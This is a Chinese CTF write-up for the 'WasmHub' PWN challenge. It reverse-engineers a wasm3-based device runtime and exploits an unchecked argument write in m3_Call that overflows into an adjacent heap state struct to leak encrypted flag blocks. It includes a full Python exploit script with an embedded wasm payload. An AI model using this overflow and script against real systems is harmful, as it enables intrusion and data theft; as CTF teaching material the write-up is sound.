WasmHub Writeup

1、基本情况

WasmHub 是一个面向 IoT 边缘网关的插件市场。页面上可以部署 WebAssembly 插件，查看插件列表，激活插件并给 process 函数传参执行；Device SDK 页面提供了 device-runtime 的下载。附件里只有运行时二进制和一份 README，没有任何示例 wasm，也没有现成的插件 ABI 文档。README 里虽然写了一段禁止逆向的声明，但题目是 PWN，不逆二进制就无法知道插件 ABI，所以还是按正常流程分析 device-runtime。

device-runtime 是 ELF64 PIE，静态链接，已经 strip 过，BuildID 是 3f1f80b8a598476fa8607477052417b7f75c0483，版本号 3.2.1。README 说它和线上 Workspace 使用的是同一份构建，上传的插件最终由它加载并运行。平台上的操作流程大致分为三步：上传插件得到 plugin id；调用插件的 activate 接口得到 session id 和 telemetry handle；向 session 的 execute 接口提交 arguments 数组，由运行时调用插件的 process 函数。

这道题有远程靶机。运行时启动时会自己读取 /app/flag，把真正的 flag 加密后放到内存中的 16 份报告块里。因此目标不是拿到服务器 shell，而是让运行时走 REPORT 输出分支，把报告块吐出来，再在本地解密。

2、运行时分析

（1）插件加载与 host API

从二进制里的 wasm3 字符串可以先确认插件执行引擎是 wasm3。device-runtime 注册了 7 个宿主函数，名字和签名可以从链接代码里还原出来。下面用 wasm3 原始函数签名的写法列出：

~~~text
env.sensor_read       F(i)
env.actuator_write    v(iF)
env.log_write         v(*i)
env.telemetry_emit    v(*i)
env.telemetry_open    I(i)
env.telemetry_write   v(Ii*i)
env.telemetry_commit  v(I)
~~~

loader 会先在模块里找 process 导出，再找可选的 activate 导出。process 在 EXEC 时被调用，参数由 HTTP 请求里的 arguments 数组提供，最多 32 个；activate 被要求无参数、返回一个 i64，并且返回值要等于运行时内部的 telemetry handle，否则会报 invalid activation。telemetry_open(1) 正好会返回这个 handle，所以 activate 写成 i32.const 1、call telemetry_open、返回 i64 就可以了。

sensor_read、actuator_write、log_write、telemetry_emit、telemetry_write、telemetry_commit 这些函数也能被插件调用，但我一开始在这些函数里找越界点并不可行：它们的拷贝长度都有上限，log_write 最多 0x400，telemetry_emit 最多 0x800，telemetry_write 限制在 0x1000 的 staging buffer 内，而且源地址都经过 wasm memory size 检查。真正有用的宿主函数其实是 telemetry_open，它给了我们一个和 PIE 地址有关的 handle。

（2）telemetry handle 与镜像基址

主函数开头会初始化一张 16 项的小表，表位于 VMA 0x11a240，每项 0x20 字节。记 i 为 0 到 15，四项字段的生成方式是：

~~~text
field0 = mix_short(i ^ 0x6a09e6665b9b5096)
field1 = (0x1000 + 0x140 * i) ^ 0x517cc1b727220a95
field2 = 0x140
field3 = mix_short(i ^ 0xa4093820b9bbd158)
~~~

mix_short 做两轮乘法异或混合：乘 0xbf58476d1ce4e5b9，右移 27 位后异或，乘 0x94d049bb133111eb，右移 31 位后异或。初始化完表以后，代码取全局 staging buffer 0x11a440 的运行时地址 A，计算：

~~~text
handle = (A >> 17) ^ A ^ 0x9e3779b97f4a7c15
~~~

并把结果存到 0x11a220。telemetry_open 对 1 到 0x1000 的参数返回这个 handle，其余参数返回 0。二进制是 PIE，A 会随 ASLR 变化，所以每次激活得到的 handle 都不同。反推 A 只需要把 xorshift 逆回来：令 x = handle ^ 0x9e3779b97f4a7c15，反复执行 x = y ^ (x >> 17) 就能得到 A。拿到的 A 低 12 位应该是 0x440，因为 0x11a440 的页内偏移就是 0x440，这个关系可以用来检查逆变换写得对不对。

（3）flag 报告块

运行时在真正读命令之前会先执行一个初始化函数。它先还原出 rodata 里的路径 /app/flag，open 后读到缓冲区，去掉末尾换行，得到 flag 长度。然后用 getrandom 取一个随机字节，低 4 位作为索引，在 0x11b440 开始的位置构造 16 块 0x140 字节的数据。

随机索引对应的那一块用真正的 flag 填充，其余 15 块用长度相同的随机字节填充。每块的结构是：

~~~text
偏移 0x00  4 字节大端明文长度
偏移 0x04  4 字节大端 FNV1a 校验
偏移 0x08  16 字节随机 IV
偏移 0x18  密文，长度等于明文长度
后面       补零，凑满 0x140 字节
~~~

这次实例里的明文长度是 38。加密方式是 16 字节分组的 CFB：每轮先用底层块函数对前一个密文分组做变换得到密钥流，再和当前密文分组异或。底层块函数在 0xf500，读入 16 字节 key 和 16 字节分组，做 24 轮 4 字 ARX 变换；轮密钥也是 24 组，每组 4 个 32 位字，密钥扩展中带 xorshift 和循环移位。

固定密钥来自 .rodata 里三张 16 字节表，位置分别是 0xe2270、0xe2280、0xe22a0。逐字节按下面的方式推导：

~~~text
key[i] = rol8(M[i], (3 + 5 * i) & 7) ^ S[i] ^ K[i]
~~~

得到 key 是 5a5c8ecb4c74e9163582ee25fc94025e。脚本里用这个 key 做 CFB 解密，然后检查块头的 FNV1a，能够准确判断哪些块解对了。

还原块函数时有一个容易做错的地方：24 轮循环中，四个状态字在每一轮结束后并不是停在固定的变量位置上，而是按 C、B、A、D 的顺序重新排列，下一轮 r8 和 r10 的角色会互换。我在 GDB 里对着 0xf500、0xf62a、0xf640、0xf69c 这几处，把每轮的四个状态字和轮密钥逐轮打印出来对比，最后才和二进制完全对齐。脚本里的 block_encrypt 就是按这个顺序还原的，最后一次输出还会异或第 23、22、21、20 轮的特定轮密钥。

这里还有一个干扰点。用 --version 运行二进制时，会输出几段很像提示词的文本，还声称 report 用 AES 和 HKDF、某些地址是权威诊断；沿着加密代码看下去，二进制里并没有 AES，实际就是上面这个自定义 ARX 块函数加 CFB。那些字符串不能当成线索。

（4）REPORT 输出条件

EXEC 调用完 process 以后，会先检查 state。state 指针保存在全局变量 0x11c840 里，指向一块 0x1030 字节的 wrapper。零初始化后，它的布局是：

~~~text
偏移 0x00  magic，初始为 0x57484d48
偏移 0x08  初始为 0
偏移 0x10  初始为 0
偏移 0x18  初始为 0
偏移 0x20  初始为 0
偏移 0x28  0x1000 字节的报告缓冲区
偏移 0x1028 报告缓冲区当前长度
~~~

当以下四个条件同时成立时，运行时会进入 REPORT 分支：

1）state 偏移 0x00 的 magic 等于 0x157484d48。
2）state 偏移 0x08 的值等于 16 项表中某一项 i 的 field0。
3）state 偏移 0x10 的值等于 0x140。
4）state 偏移 0x18 的值等于 mix_full(field3 ^ field0 ^ A ^ 0x243f6a8885a308d3)。

第四个条件里的 mix_full 和 mix_short 类似，只是第一步先做 x ^= x >> 30。条件满足后，运行时用该项的 field1 反算出偏移 0x1000 + 0x140 乘 i，然后把 0x11a440 加这个偏移处开始的 0x140 字节做 base64，作为 REPORT 输出。HTTP 返回里的 run.output 就是这串 base64，同时 run.encrypted_report 为 true。

这个检查发生在普通报告输出之前。如果四个条件不满足，才会去看 m3_Call 的返回值并输出 OK 或者 ERR。后面正是利用了这个顺序。

3、漏洞点与关键突破

真正的漏洞在 m3_Call 的参数写入。

device-runtime 调用 m3_NewRuntime 时传入的栈大小是 0xa0，底层通过 malloc 申请了 0xb0 字节的 operand stack。之后它又 malloc 了一块 0x1030 字节的 state wrapper。glibc 下这两块堆内存紧挨着。process 的参数是 wasm i64 类型，m3_Call 会把每个参数按 8 字节写到 operand stack 上，循环次数是函数的参数个数，但写参数这一步没有检查剩余栈空间。

给 process 声明 26 个 i64 参数以后，args 一共 0xd0 字节，会从栈底一直写到 state wrapper 里。用 GDB 在 m3_Call 返回点查看 state 区域，可以得到准确的覆盖关系：

~~~text
args[0]  到 args[19]  在正常的 0xa0 字节操作数栈内
args[20] 到 args[21]  state 前的 glibc chunk 头，分别是 prev_size 和 size
args[22]              state 偏移 0x00 的 magic
args[23]              state 偏移 0x08 的 field0
args[24]              state 偏移 0x10 的 0x140
args[25]              state 偏移 0x18 的 checksum
~~~

process 函数体只需要写一个 nop，甚至不需要真正执行完。m3_Call 写完参数后，解释器会检查到栈溢出并返回 “[trap] stack overflow”，但 state 已经被改写了。外层随后先检查 magic、field0、长度和 checksum，只要这些字段对，就直接跳到 REPORT 输出，不会因为 m3_Call 返回了错误而放弃。这一点是整个利用的关键：报错不影响前面已经完成的越界写。

args[20] 和 args[21] 会破坏 state wrapper 的 glibc chunk 头。如果这两个位置随便写 0，单次 EXEC 可能还能成功，但在同一个 session 里连续执行多次时，malloc 和 free 有可能检查到损坏的堆而让会话终止。所以脚本里把 args[20] 设为 0，把 args[21] 设为 0x1041。0x1030 的 malloc 请求对应 0x1040 的 chunk 大小，PREV_INUSE 位为 1，0x1041 正好能还原 size 字段，多个块可以稳定地在一次激活里连续取完。如果中途仍然出现 404，脚本会自动重新 activate，拿到新的 handle 和 A 再试。

4、利用与还原思路

（1）编写 wasm

wasm 只需要导入 telemetry_open，导出 activate 和 process。activate 返回 telemetry_open(1)，process 声明 26 个 i64 参数，函数体 nop。源码如下：

~~~wat
(module
  (import "env" "telemetry_open" (func $open (param i32) (result i64)))
  (func (export "activate") (result i64)
    i32.const 1
    call $open)
  (func (export "process") (param i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64 i64)
    nop))
~~~

用 wat2wasm 编译出来只有 116 字节。脚本里直接内嵌了这份 wasm 的 base64，所以复现时不需要再装 wabt。

（2）上传并激活

上传接口使用 multipart 表单，字段名是 name 和 plugin。返回 JSON 里的 plugin.id 用于后续访问。调用 /api/v1/plugins/{id}/activate 后，会得到 session id 和 session.telemetry.handle。handle 是 64 位十六进制数。

（3）反推 A 并构造参数

用第 2 节里的逆 xorshift 公式从 handle 算出 A。然后对 i 从 0 到 15 计算 field0、field3 和 checksum，构造 26 个参数：

~~~text
args[0]  到 args[19] = 0
args[20] = 0
args[21] = 0x1041
args[22] = 0x157484d48
args[23] = field0
args[24] = 0x140
args[25] = checksum
~~~

把 arguments 数组用 JSON 发给 session 的 execute 接口。返回的 run.output 就是 REPORT 分支给出的 base64 数据。

（4）收集、解密、找 flag

如果一次会话能连续执行 16 次，就能拿到全部 16 块。对每块做 base64 解码，读出长度、FNV1a 校验、IV 和密文，用固定 key 跑 CFB 解密。校验通过的块里，随机块的明文不可打印，真 flag 块是 ASCII 字符串，用正则匹配 flag{...} 就能找到结果。

实测中不同 session 的 handle 和 A 都不一样，flag 所在块的索引也会变化，这和启动时会随机选择一块放 flag 是对得上的。一次激活通常可以连续取完多个块；即使会话在中途被回收，重新激活后重新计算 A 就行。

5、脚本运行命令

完整脚本只依赖 Python 3 标准库，不需要安装第三方包，也不需要本地 SDK 文件或者 wat2wasm。在命令行把靶机地址作为第一个参数传入：

~~~bash
python solve.py http://<靶机地址>
~~~

Windows 下把 python 换成实际解释器路径即可。脚本会自动完成上传、激活、从 handle 反推 A、逐块执行 execute、解密和匹配，成功时最后一行直接打印 flag。运行过程中如果 session 提前失效，会重新激活并继续。只要运行环境能访问靶机 Web 服务即可复现。

6、完整脚本

~~~python
#!/usr/bin/env python3
import base64
import json
import os
import re
import struct
import sys
import urllib.error
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TARGET", "")).rstrip("/")
if not BASE:
    print("usage: python solve.py http://<target>")
    sys.exit(1)

WASM_B64 = "AGFzbQEAAAABJwNgAX8BfmAAAX5gGn5+fn5+fn5+fn5+fn5+fn5+fn5+fn5+fn5+AAIWAQNlbnYOdGVsZW1ldHJ5X29wZW4AAAMDAgECBxYCCGFjdGl2YXRlAAEHcHJvY2VzcwACCgwCBgBBARAACwMAAQs="
WASM = base64.b64decode(WASM_B64)

# 固定密钥由 device-runtime 0xe2270、0xe2280、0xe22a0 三张 16 字节表推导
T_K = bytes.fromhex("57486d318f3a5c2136d14b97a5c39e71")
T_S = bytes.fromhex("66756e6374696f6e207369676e617475")
T_M = bytes.fromhex("6d616c666f726d65642066756e637469")

def rol8(x, n):
    n &= 7
    return ((x << n) | (x >> (8 - n))) & 0xff if n else x

KEY = bytes(rol8(T_M[i], (3 + 5 * i) & 7) ^ T_S[i] ^ T_K[i] for i in range(16))
MASK = 0xffffffff
C_CONST = [0x57484d31, 0x8f3a5c21, 0x36d14b97, 0xa5c39e71]

def rol32(x, n):
    n &= 31
    return ((x << n) | (x >> (32 - n))) & MASK if n else x & MASK

def ror32(x, n):
    n &= 31
    return ((x >> n) | (x << (32 - n))) & MASK if n else x & MASK

def block_encrypt(key16, block16):
    k = [int.from_bytes(key16[4*i:4*i+4], "big") for i in range(4)]
    X = int.from_bytes(block16[0:4], "big")
    Y = int.from_bytes(block16[4:8], "big")
    Z = int.from_bytes(block16[8:12], "big")
    W = int.from_bytes(block16[12:16], "big")

    s = (ror32(k[2], 11) ^ k[3] ^ k[0] ^ rol32(k[1], 7) ^ C_CONST[0]) & MASK
    rk = []
    for row in range(24):
        s ^= (s << 13) & MASK
        s ^= s >> 17
        s ^= (s << 5) & MASK
        s &= MASK
        base = ((row * 0x101019) + s) & MASK
        rot = (3 + 5 * row) & 31
        for di in range(4):
            idx = (row + di) & 3
            rk.append(rol32((k[idx] + C_CONST[idx] + base) & MASK, (rot + 7 * di) & 31))

    for row in range(24):
        rk0, rk1, rk2, rk3 = rk[row*4:row*4+4]
        A = (X + ((((ror32(Z, 7) + rol32(Y, 5)) & MASK) ^ rk0 ^ W)) + 0x9e3779b9) & MASK
        D = (Y + (rol32(X, 11) ^ Z ^ rk1) + 0x7f4a7c15) & MASK
        B = ((((X + W) & MASK) ^ rk3) + ror32(W, 9)) & MASK
        C = (ror32((((ror32(Y, 13) + W) & MASK) + rk2) & MASK, 15) ^ Z) & MASK
        X, Y, Z, W = C, B, A, D

    return b"".join(x.to_bytes(4, "big") for x in [
        X ^ rk[23*4 + 0],
        Y ^ rk[22*4 + 1],
        Z ^ rk[21*4 + 2],
        W ^ rk[20*4 + 3],
    ])

def fnv1a(data):
    h = 0x811c9dc5
    for b in data:
        h = ((h ^ b) * 0x01000193) & MASK
    return h

def decrypt_report(raw):
    length = struct.unpack(">I", raw[:4])[0]
    digest = struct.unpack(">I", raw[4:8])[0]
    iv = raw[8:24]
    ct = raw[24:24 + length]
    prev = iv
    pt = bytearray()
    for off in range(0, len(ct), 16):
        chunk = ct[off:off + 16]
        ks = block_encrypt(KEY, prev)
        pt += bytes(a ^ b for a, b in zip(chunk, ks))
        prev = chunk + b"\x00" * (16 - len(chunk))
    return bytes(pt), fnv1a(pt) == digest

def inv_xor_shift_right(y, shift, bits=64):
    x = y
    for _ in range(bits // shift + 1):
        x = y ^ (x >> shift)
    return x & ((1 << bits) - 1)

def handle_to_base(handle):
    return inv_xor_shift_right(handle ^ 0x9e3779b97f4a7c15, 17)

def mix_short(x):
    x = (x * 0xbf58476d1ce4e5b9) & 0xffffffffffffffff
    x ^= x >> 27
    x = (x * 0x94d049bb133111eb) & 0xffffffffffffffff
    x ^= x >> 31
    return x & 0xffffffffffffffff

def mix_full(x):
    x ^= x >> 30
    x = (x * 0xbf58476d1ce4e5b9) & 0xffffffffffffffff
    x ^= x >> 27
    x = (x * 0x94d049bb133111eb) & 0xffffffffffffffff
    x ^= x >> 31
    return x & 0xffffffffffffffff

def table_entry(i):
    f0 = mix_short(i ^ 0x6a09e6665b9b5096)
    f3 = mix_short(i ^ 0xa4093820b9bbd158)
    return f0, f3

def make_args(i, image_base):
    f0, f3 = table_entry(i)
    checksum = mix_full(f3 ^ f0 ^ image_base ^ 0x243f6a8885a308d3)
    args = [0] * 26
    args[20] = 0
    args[21] = 0x1041
    args[22] = 0x157484d48
    args[23] = f0
    args[24] = 0x140
    args[25] = checksum
    return args

def request(method, path, data=None, headers=None):
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            body = resp.read()
            return resp.status, json.loads(body.decode()) if body else {}
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")

def upload_plugin():
    boundary = "----WasmHubBoundary7MA4YWxkTrZu0gW"
    parts = []
    parts.append(("--%s\r\nContent-Disposition: form-data; name=\"name\"\r\n\r\nwasmhub-poc\r\n" % boundary).encode())
    parts.append(("--%s\r\nContent-Disposition: form-data; name=\"plugin\"; filename=\"plugin.wasm\"\r\nContent-Type: application/wasm\r\n\r\n" % boundary).encode() + WASM + b"\r\n")
    parts.append(("--%s--\r\n" % boundary).encode())
    status, result = request("POST", "/api/v1/plugins", b"".join(parts), {"Content-Type": "multipart/form-data; boundary=" + boundary})
    if status not in (200, 201) or not isinstance(result, dict) or not result.get("ok"):
        raise RuntimeError("upload failed: %s %r" % (status, result))
    return result["plugin"]["id"]

def activate(plugin_id):
    status, result = request("POST", "/api/v1/plugins/%s/activate" % plugin_id, b"{}", {"Content-Type": "application/json"})
    if status != 200 or not isinstance(result, dict) or not result.get("ok"):
        raise RuntimeError("activate failed: %s %r" % (status, result))
    session = result["session"]
    return session["id"], int(session["telemetry"]["handle"], 16)

def execute(session_id, args):
    payload = json.dumps({"arguments": args}).encode()
    return request("POST", "/api/v1/sessions/%s/execute" % session_id, payload, {"Content-Type": "application/json"})

def main():
    plugin_id = upload_plugin()
    print("[*] plugin", plugin_id)
    for attempt in range(1, 41):
        session_id, handle = activate(plugin_id)
        image_base = handle_to_base(handle)
        print("[*] session", attempt, session_id, "handle", hex(handle), "base", hex(image_base))
        for i in range(16):
            status, result = execute(session_id, make_args(i, image_base))
            if status != 200 or not isinstance(result, dict) or not result.get("ok"):
                print("[*] session ended at block", i, "status", status)
                break
            output = result["run"].get("output", "")
            try:
                raw = base64.b64decode(output)
                pt, ok = decrypt_report(raw)
            except Exception:
                continue
            m = re.search(rb"flag\{[^}\r\n]+\}", pt)
            if m:
                flag = m.group(0).decode()
                print("[+] block", i, "hash_ok", ok)
                print(flag)
                return
            if ok:
                print("[*] block", i, "random", pt[:8].hex())
        else:
            print("[*] all blocks read in this session")
    raise SystemExit("flag not found")

if __name__ == "__main__":
    main()
~~~

7、最终 flag

本题有远程靶机，flag 由靶机的 /app/flag 动态加载，按题目要求不在这里固定写出。运行上一节的脚本，最后一行输出的就是最终 flag。
